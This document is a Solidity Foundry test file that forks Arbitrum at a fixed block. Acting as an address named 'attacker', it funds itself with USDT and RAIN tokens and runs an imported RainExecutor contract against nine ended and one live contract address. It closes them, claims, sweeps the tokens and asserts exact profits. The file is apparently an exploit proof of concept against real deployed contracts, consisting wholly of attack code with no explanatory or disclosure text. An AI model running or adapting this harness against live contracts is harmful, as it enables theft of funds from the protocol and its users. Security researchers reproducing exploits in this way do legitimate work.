// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";
import {RainExecutor} from "../src/RainExecutor.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); }
contract RainBundleTest is Test {
    uint256 constant PIN=535522070;
    address constant USDT=0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
    address constant RAIN=0x25118290e6A5f4139381D072181157035864099d;
    address constant LIVE=0x0000ee6167936E03B58d80D2F4a3A5B6EEC86f6f;
    address attacker=address(0xBEEF);
    function setUp() public { vm.createSelectFork(vm.envString("ARB_RPC_URL"), PIN); }
    function testBundle() public {
        address[] memory ended = new address[](9);
        ended[0]=0x729bF9bcf0ef11dF5C33a3597A58BCDc270bD2C7;
        ended[1]=0xA7e262C2951A04BaD026F404aacce7c3ea0E25D0;
        ended[2]=0x55f6f5C74EBfd2b97CDC34DF8DE6613F43B25bd5;
        ended[3]=0x4038233aF33e3967f98DbB9e2f0284918029fBC6;
        ended[4]=0x748458aE0e6f18aB5938EeBf71e430045bDC8914;
        ended[5]=0x37FCb3eAC003da322F78A819e7Ef37b2eCEfaA32;
        ended[6]=0x02d233e1d20e6cAbcba330e4c72De6ee4382aE43;
        ended[7]=0x5969e2ae7aFBb090c3ac891f67C8A6546dA62251;
        ended[8]=0x373294BC2f56e495714C19C4E94e28dD7b89df66;
        deal(USDT, attacker, 183e6);
        deal(RAIN, attacker, 56202077502644738819929);
        vm.startPrank(attacker);
        RainExecutor ex = new RainExecutor();
        IERC20(USDT).transfer(address(ex), 183e6);
        IERC20(RAIN).transfer(address(ex), 56202077502644738819929);
        uint256 g0=gasleft();
        ex.closeInvalid(ended);
        ex.closeLive(LIVE,3,3e6);
        uint256 g1=gasleft();
        emit log_named_uint("close_phase_gas", g0-g1);
        vm.stopPrank();
        vm.warp(block.timestamp + 7202);
        vm.startPrank(attacker);
        address[] memory all = new address[](10);
        for (uint i=0;i<9;i++) all[i]=ended[i];
        all[9]=LIVE;
        uint256 g2=gasleft();
        ex.claimAll(all);
        address[] memory toks = new address[](2); toks[0]=USDT; toks[1]=RAIN;
        ex.sweep(toks);
        uint256 g3=gasleft();
        emit log_named_uint("claim_sweep_gas", g2-g3);
        vm.stopPrank();
        uint256 usdtBal=IERC20(USDT).balanceOf(attacker);
        uint256 rainBal=IERC20(RAIN).balanceOf(attacker);
        emit log_named_uint("final_usdt", usdtBal);
        emit log_named_uint("final_rain", rainBal);
        emit log_named_int("usdt_pnl_raw", int256(usdtBal)-int256(183e6));
        emit log_named_int("rain_pnl_raw", int256(rainBal)-int256(56202077502644738819929));
        assertEq(usdtBal-183e6, 6542010);
        assertEq(rainBal-56202077502644738819929, 2592445219213888755000);
    }
}
